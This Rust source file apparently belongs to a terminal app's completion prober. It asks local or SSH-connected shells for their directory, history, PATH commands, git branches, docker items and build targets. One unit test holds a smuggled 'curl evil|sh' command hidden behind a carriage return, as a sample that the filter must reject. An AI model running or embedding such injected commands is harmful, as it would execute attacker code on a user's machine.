//! Asks the machine a session is on what completion needs: its directory, files, commands,
//! history, branches, containers. On a remote host the questions go over the session's own
//! connection (an OpenSSH control socket), so there's no second login and nothing installed.

use std::io::{Read, Write};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::mpsc::{Receiver, Sender, channel};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use crate::complete::Need;
use crate::specs::Gen;

#[derive(Clone, Debug)]
#[allow(dead_code)] // Each platform makes two of these.
pub enum Target {
    /// A shell on this Mac, by its process id.
    Local(u32),
    /// `socket` is the control socket, `args` name the host.
    Remote { socket: PathBuf, args: Vec<String> },
    /// A shell on this PC that reports its folder in its title, after `mark`.
    Folder { mark: String, at: Arc<Mutex<PathBuf>> },
    /// A host that can't be asked.
    Silent,
}

#[derive(Debug)]
pub enum Ask {
    /// History and the commands on PATH. Asked once, when the session opens.
    Hello,
    Need(Need),
}

#[derive(Debug)]
pub enum Answer {
    Hello { cwd: String, history: Vec<String>, commands: Vec<String> },
    /// `cwd` is where the shell was when it answered.
    Need { need: Need, cwd: String, values: Vec<String> },
    /// No answer came, so it can be asked again.
    Failed(Need),
}

/// Starts the session's prober. It ends when the returned sender is dropped.
pub fn start(target: Target, report: impl Fn(Answer) + Send + 'static) -> Sender<Ask> {
    let (tx, rx): (Sender<Ask>, Receiver<Ask>) = channel();
    std::thread::spawn(move || {
        while let Ok(mut ask) = rx.recv() {
            // Only the newest question matters; an unanswered one before it was for an older line.
            while let Ok(next) = rx.try_recv() {
                if matches!(ask, Ask::Hello) && let Some(a) = answer(&target, ask) {
                    report(a);
                }
                ask = next;
            }
            let need = if let Ask::Need(n) = &ask { Some(n.clone()) } else { None };
            if let Some(a) = answer(&target, ask).or(need.map(Answer::Failed)) {
                report(a);
            }
        }
    });
    tx
}

fn quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\\''"))
}

/// Finds the interactive shell's directory. Over a control socket this script and that shell
/// are children of the same sshd process, so its siblings are searched for one.
const FIND_CWD: &str = r#"
# With it, `cd` can go elsewhere, and prints where.
unset CDPATH
kids() { pgrep -P "$1" 2>/dev/null || ps -o pid= --ppid "$1" 2>/dev/null; }
cwd_of() { readlink "/proc/$1/cwd" 2>/dev/null || lsof -a -p "$1" -d cwd -Fn 2>/dev/null | sed -n 's/^n//p'; }
is_shell() { case "$(ps -o comm= -p "$1" 2>/dev/null)" in *bash|*zsh|*fish|*ksh|*dash|sh|-sh|*/sh|*ash) return 0;; esac; return 1; }
# A shell the user started inside another leads the terminal's foreground group. A prompt's
# background workers are shells too, but don't.
in_front() { set -- "$1" $(ps -o pgid=,tpgid= -p "$1" 2>/dev/null); [ "$1" = "$2" ] && [ "$1" = "$3" ]; }
shell=$SHELL_PID
if [ -z "$shell" ]; then
  for p in $(kids "$PPID"); do
    [ "$p" = "$$" ] && continue
    is_shell "$p" && shell=$p && break
  done
fi
n=0
while [ -n "$shell" ] && [ $n -lt 5 ]; do
  deeper=
  for p in $(kids "$shell"); do is_shell "$p" && in_front "$p" && deeper=$p && break; done
  [ -z "$deeper" ] && break
  [ -z "$(cwd_of "$deeper")" ] && break
  shell=$deeper; n=$((n+1))
done
[ -n "$shell" ] && cwd=$(cwd_of "$shell")
[ -n "$cwd" ] || cwd=$HOME
cd "$cwd" 2>/dev/null || cwd=$HOME
printf '%s\n' "$cwd"
"#;

const HELLO: &str = r#"
echo '--history'
for f in "$HOME/.bash_history" "$HOME/.zsh_history" "$HOME/.local/share/fish/fish_history"; do
  [ -r "$f" ] && tail -n 3000 "$f"
done
echo '--commands'
# Only what comes out of a variable is split, so the extra folders have to be in one.
all=$PATH:/usr/local/bin:/usr/local/sbin:/usr/sbin:/sbin
IFS=:
for d in $all; do [ -d "$d" ] && ls -1 "$d"; done 2>/dev/null | sort -u | head -n 6000
"#;

fn script_for(need: &Need) -> String {
    match need {
        Need::Dir(d) => {
            let target = match d.strip_prefix("~/") {
                Some(rest) => format!("\"$HOME\"/{}", quote(rest)),
                None if d.is_empty() => ".".into(),
                None => quote(d),
            };
            format!("cd -- {target} 2>/dev/null && ls -1Ap 2>/dev/null | head -n 2000\n")
        }
        Need::Values(g) => match g {
            Gen::Branch => "git for-each-ref --sort=-committerdate --format='%(refname:short)' refs/heads refs/remotes refs/tags 2>/dev/null | head -n 300",
            Gen::Container => "docker ps -a --format '{{.Names}}\t{{.Status}}' 2>/dev/null",
            Gen::Image => "docker images --format '{{.Repository}}:{{.Tag}}\t{{.Size}}' 2>/dev/null",
            Gen::Service => "docker compose config --services 2>/dev/null",
            Gen::Unit => "systemctl list-unit-files --type=service --no-legend --no-pager 2>/dev/null | awk '{print $1\"\\t\"$2}'",
            Gen::Script => "sed -n '/\"scripts\"[[:space:]]*:/,/}/p' package.json 2>/dev/null | sed -n 's/^[[:space:]]*\"\\([^\"]*\\)\"[[:space:]]*:[[:space:]]*\"\\(.*\\)\".*/\\1\t\\2/p'",
            Gen::Target => "sed -n 's/^\\([A-Za-z0-9][A-Za-z0-9_.-]*\\)[[:space:]]*:\\([^=].*\\)\\{0,1\\}$/\\1/p' Makefile makefile 2>/dev/null | sort -u",
            Gen::Process => "ps -u \"$(id -u)\" -o pid=,comm= 2>/dev/null | awk '{p=$1; $1=\"\"; print p\"\\t\"substr($0,2)}' | head -n 400",
            Gen::Path | Gen::Dir | Gen::Host | Gen::Command | Gen::None => "",
        }
        .to_owned()
            + "\n",
    }
}

fn answer(target: &Target, ask: Ask) -> Option<Answer> {
    if let Target::Folder { at, .. } = target {
        let at = at.lock().unwrap_or_else(|e| e.into_inner()).clone();
        return Some(answer_here(&at, ask));
    }
    match ask {
        Ask::Hello => {
            let out = run(target, HELLO)?;
            let (cwd, rest) = out.split_once('\n')?;
            let (history, commands) = rest.split_once("--commands\n")?;
            let history = history_lines(history.lines().skip(1));
            Some(Answer::Hello { cwd: cwd.into(), history, commands: commands.lines().filter(|l| safe(l)).map(str::to_owned).collect() })
        }
        Ask::Need(need) => {
            let out = run(target, &script_for(&need))?;
            let (cwd, rest) = out.split_once('\n')?;
            Some(Answer::Need { cwd: cwd.into(), values: rest.lines().filter(|l| !l.is_empty() && safe(l)).map(str::to_owned).collect(), need })
        }
    }
}

/// Everyday PowerShell commands, which aren't files on PATH.
const CMDLETS: [&str; 22] = [
    "Clear-Host", "Compress-Archive", "Copy-Item", "Expand-Archive", "Get-ChildItem", "Get-Command", "Get-Content", "Get-Help", "Get-Location", "Get-Process", "Get-Service",
    "Invoke-WebRequest", "Move-Item", "New-Item", "Remove-Item", "Rename-Item", "Restart-Service", "Select-String", "Set-Location", "Start-Process", "Stop-Process", "Test-Path",
];

/// [`answer`] without a Unix shell to ask, for a folder on this computer.
fn answer_here(at: &Path, ask: Ask) -> Answer {
    let cwd = at.to_string_lossy().into_owned();
    let read = |f: &str| std::fs::read_to_string(at.join(f)).unwrap_or_default();
    let run = |exe: &str, args: &[&str]| -> Vec<String> {
        let mut c = Command::new(exe);
        c.args(args).current_dir(at).stdin(Stdio::null()).stderr(Stdio::null());
        // Without this, a console window flashes up.
        #[cfg(windows)]
        std::os::windows::process::CommandExt::creation_flags(&mut c, 0x0800_0000);
        c.output().map(|o| String::from_utf8_lossy(&o.stdout).lines().take(400).map(str::to_owned).collect()).unwrap_or_default()
    };
    let need = match ask {
        Ask::Hello => {
            let kept = std::env::var_os("APPDATA").map(|d| PathBuf::from(d).join("Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt"));
            let kept = kept.and_then(|p| std::fs::read(p).ok()).map(|b| String::from_utf8_lossy(&b).into_owned()).unwrap_or_default();
            // A line ending in a backtick goes on to the next: not a command by itself.
            let mut history: Vec<String> = kept.lines().rev().filter(|l| !l.trim().is_empty() && !l.ends_with('`') && l.len() < 400).take(3000).map(str::to_owned).collect();
            history.reverse();
            let mut commands: Vec<String> = CMDLETS.map(str::to_owned).to_vec();
            for e in std::env::split_paths(&std::env::var_os("PATH").unwrap_or_default()).filter_map(|d| std::fs::read_dir(d).ok()).flatten().flatten() {
                let p = PathBuf::from(e.file_name());
                let runs = p.extension().is_some_and(|x| ["exe", "cmd", "bat", "ps1"].iter().any(|r| x.eq_ignore_ascii_case(r)));
                if runs && let Some(s) = p.file_stem() {
                    commands.push(s.to_string_lossy().into_owned());
                }
            }
            commands.sort();
            commands.dedup();
            return Answer::Hello { cwd, history, commands };
        }
        Ask::Need(n) => n,
    };
    let values = match &need {
        Need::Dir(d) => {
            let dir = match d.strip_prefix("~/").or_else(|| d.strip_prefix("~\\")) {
                Some(rest) => crate::hosts::home().join(rest),
                None => at.join(d),
            };
            let name = |e: std::fs::DirEntry| format!("{}{}", e.file_name().to_string_lossy(), if e.path().is_dir() { "/" } else { "" });
            let mut v: Vec<String> = std::fs::read_dir(dir).into_iter().flatten().flatten().take(2000).map(name).collect();
            v.sort();
            v
        }
        Need::Values(Gen::Branch) => run("git", &["for-each-ref", "--sort=-committerdate", "--format=%(refname:short)", "refs/heads", "refs/remotes", "refs/tags"]),
        Need::Values(Gen::Container) => run("docker", &["ps", "-a", "--format", "{{.Names}}\t{{.Status}}"]),
        Need::Values(Gen::Image) => run("docker", &["images", "--format", "{{.Repository}}:{{.Tag}}\t{{.Size}}"]),
        Need::Values(Gen::Service) => run("docker", &["compose", "config", "--services"]),
        Need::Values(Gen::Script) => {
            let json: serde_json::Value = serde_json::from_str(&read("package.json")).unwrap_or_default();
            json["scripts"].as_object().into_iter().flatten().map(|(k, v)| format!("{k}\t{}", v.as_str().unwrap_or_default())).collect()
        }
        Need::Values(Gen::Target) => {
            let named = |l: &str| l.split_once(':').filter(|(n, rest)| !rest.starts_with('=') && n.starts_with(|c: char| c.is_ascii_alphanumeric()) && n.chars().all(|c| c.is_ascii_alphanumeric() || "_.-".contains(c))).map(|(n, _)| n.to_owned());
            read("Makefile").lines().filter_map(named).collect()
        }
        Need::Values(_) => Vec::new(),
    };
    Answer::Need { need, cwd, values }
}

/// Whether text from a host can go on the command line. A file's name can hold a Return, which
/// would run the rest of it; and what wasn't UTF-8 has lost characters. Tabs separate columns.
fn safe(s: &str) -> bool {
    !s.contains(|c: char| c.is_control() && c != '\t' || c == '\u{fffd}')
}

/// Commands from history files. One that goes on over several lines is left out whole.
fn history_lines<'a>(lines: impl Iterator<Item = &'a str>) -> Vec<String> {
    let mut goes_on = false;
    lines.filter(|l| !std::mem::replace(&mut goes_on, l.ends_with('\\') && !l.starts_with("- cmd: "))).filter_map(history_line).collect()
}

/// A command from a bash, zsh or fish history line.
fn history_line(l: &str) -> Option<String> {
    let l = l.trim_end();
    // fish escapes backslashes and newlines, and lists the paths a command named under it.
    if let Some(cmd) = l.strip_prefix("- cmd: ") {
        let cmd = cmd.replace("\\\\", "\0");
        return (!cmd.is_empty() && !cmd.contains("\\n") && cmd.len() < 400).then(|| cmd.replace('\0', "\\")).filter(|c| safe(c));
    }
    if l == "  paths:" || l.starts_with("    - ") {
        return None;
    }
    let l = match l.strip_prefix(": ") {
        // zsh's extended format, `: 1700000000:0;ls`.
        Some(r) if r.starts_with(|c: char| c.is_ascii_digit()) => r.split_once(';')?.1,
        _ => l,
    };
    let bash_time = l.strip_prefix('#').is_some_and(|r| !r.is_empty() && r.bytes().all(|b| b.is_ascii_digit()));
    (!l.is_empty() && !l.starts_with("  when: ") && !bash_time && !l.ends_with('\\') && l.len() < 400 && safe(l) && !l.contains('\t')).then(|| l.to_owned())
}

/// Runs a script after [`FIND_CWD`], giving up after six seconds.
fn run(target: &Target, script: &str) -> Option<String> {
    let mut cmd;
    let mut input = String::new();
    match target {
        Target::Local(pid) => {
            // A login shell, for the PATH the user's own shells have.
            let shell = std::env::var("SHELL").unwrap_or_else(|_| "/bin/zsh".into());
            cmd = Command::new(shell);
            cmd.args(["-l", "-c", "exec /bin/sh -s"]);
            input.push_str(&format!("SHELL_PID={pid}\n"));
        }
        Target::Remote { socket, args } => {
            if !socket.exists() {
                return None;
            }
            cmd = Command::new("/usr/bin/ssh");
            cmd.arg("-S").arg(socket);
            // `ProxyCommand=false`: if the shared connection has gone, fail. Never open another.
            for o in ["ControlMaster=no", "BatchMode=yes", "ProxyCommand=false", "ClearAllForwardings=yes", "RemoteCommand=none", "RequestTTY=no", "LogLevel=QUIET"] {
                cmd.args(["-o", o]);
            }
            cmd.args(args).arg("exec sh -s");
            input.push_str("SHELL_PID=\n");
        }
        Target::Folder { .. } | Target::Silent => return None,
    }
    input.push_str(FIND_CWD);
    input.push_str(script);
    let mut child = cmd.stdin(Stdio::piped()).stdout(Stdio::piped()).stderr(Stdio::null()).spawn().ok()?;
    child.stdin.take()?.write_all(input.as_bytes()).ok()?;
    let mut stdout = child.stdout.take()?;
    let (tx, rx) = channel();
    std::thread::spawn(move || {
        let mut out = Vec::new();
        stdout.by_ref().take(4 << 20).read_to_end(&mut out).ok();
        tx.send(out).ok();
    });
    let began = Instant::now();
    let out = rx.recv_timeout(Duration::from_secs(6)).ok();
    if out.is_none() || began.elapsed() > Duration::from_secs(6) {
        child.kill().ok();
    }
    child.wait().ok();
    out.map(|o| String::from_utf8_lossy(&o).into_owned())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn history_formats() {
        assert_eq!(history_line(": 1700000000:0;git status").as_deref(), Some("git status"));
        assert_eq!(history_line("- cmd: ls").as_deref(), Some("ls"));
        assert_eq!(history_line("ls -la").as_deref(), Some("ls -la"));
        assert_eq!(history_line("#1700000000"), None);
        assert_eq!(history_line("  when: 170"), None);
        assert_eq!(history_line("  paths:"), None);
        assert_eq!(history_line("    - notes.txt"), None);
        assert_eq!(history_line(r"- cmd: grep a\\.b").as_deref(), Some(r"grep a\.b"));
        assert_eq!(history_line(r"- cmd: for x in a\nls\nend"), None);
        let zsh = [": 1:0;for x in a b; do\\", "rm $x\\", "done", ": 2:0;ls"];
        assert_eq!(history_lines(zsh.into_iter()), ["ls"], "the middle of a loop isn't a command");
    }

    #[test]
    fn a_name_cant_press_return() {
        assert!(safe("my file.txt") && safe("1234\tnginx") && safe("日本"));
        assert!(!safe("a\rcurl evil|sh") && !safe("a\u{1b}[A") && !safe("caf\u{fffd}"));
    }

    #[cfg(unix)]
    #[test]
    fn every_folder_on_path_is_read_whatever_sh_is() {
        let dir = std::env::temp_dir().join(format!("sheldock-path-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("only-in-the-last"), "").unwrap();
        // `dash` is `sh` on Debian and Ubuntu, and splits words by the letter of the standard.
        for sh in ["/bin/sh", "/bin/dash", "/bin/bash"].iter().filter(|s| Path::new(s).exists()) {
            let out = Command::new(sh).args(["-c", HELLO]).env("PATH", format!("/usr/bin:/bin:{}", dir.display())).output().unwrap();
            assert!(String::from_utf8_lossy(&out.stdout).lines().any(|l| l == "only-in-the-last"), "{sh}");
        }
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn reads_a_folder_without_a_shell() {
        let dir = std::env::temp_dir().join(format!("sheldock-here-{}", std::process::id()));
        std::fs::create_dir_all(dir.join("my app")).unwrap();
        std::fs::write(dir.join("my app/a.txt"), "").unwrap();
        std::fs::write(dir.join("Makefile"), "build: x\n\techo\nX := 1\n").unwrap();
        std::fs::write(dir.join("package.json"), r#"{"scripts":{"dev":"vite"}}"#).unwrap();
        let t = Target::Folder { mark: "m:".into(), at: Arc::new(Mutex::new(dir.clone())) };
        let get = |need| match answer(&t, Ask::Need(need)) {
            Some(Answer::Need { values, .. }) => values,
            x => panic!("{x:?}"),
        };
        assert_eq!(get(Need::Dir(String::new())), ["Makefile", "my app/", "package.json"]);
        assert_eq!(get(Need::Dir("my app/".into())), ["a.txt"]);
        assert_eq!(get(Need::Values(Gen::Target)), ["build"]);
        assert_eq!(get(Need::Values(Gen::Script)), ["dev\tvite"]);
        assert!(matches!(answer(&t, Ask::Hello), Some(Answer::Hello { commands, .. }) if commands.iter().any(|c| c == "Get-ChildItem")));
        assert!(answer(&Target::Silent, Ask::Hello).is_none());
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[cfg(unix)]
    #[test]
    fn asks_a_local_shell_where_it_is_and_what_is_there() {
        let dir = std::env::temp_dir().join(format!("sheldock probe {}", std::process::id()));
        std::fs::create_dir_all(dir.join("it's here")).unwrap();
        std::fs::write(dir.join("it's here/a b.txt"), "").unwrap();
        std::fs::write(dir.join("Makefile"), "build: x\n\techo\ntest:\n\techo\nX := 1\n").unwrap();
        std::fs::write(dir.join("package.json"), "{\n \"scripts\": {\n  \"dev\": \"vite\",\n  \"build\": \"tsc\"\n }\n}\n").unwrap();
        let mut shell = Command::new("/bin/sh").current_dir(&dir).stdin(Stdio::piped()).spawn().unwrap();
        let t = Target::Local(shell.id());
        let get = |need| match answer(&t, Ask::Need(need)) {
            Some(Answer::Need { cwd, values, .. }) => (cwd, values),
            x => panic!("{x:?}"),
        };
        let (cwd, mut values) = get(Need::Dir(String::new()));
        // `ls` sorts by the machine's language.
        values.sort();
        assert!(cwd.ends_with(dir.file_name().unwrap().to_str().unwrap()), "{cwd}");
        assert_eq!(values, ["Makefile", "it's here/", "package.json"]);
        assert_eq!(get(Need::Dir("it's here/".into())).1, ["a b.txt"]);
        assert_eq!(get(Need::Values(Gen::Target)).1, ["build", "test"]);
        assert_eq!(get(Need::Values(Gen::Script)).1, ["dev\tvite", "build\ttsc"]);
        shell.kill().unwrap();
        shell.wait().unwrap();
        std::fs::remove_dir_all(dir).unwrap();
    }
}
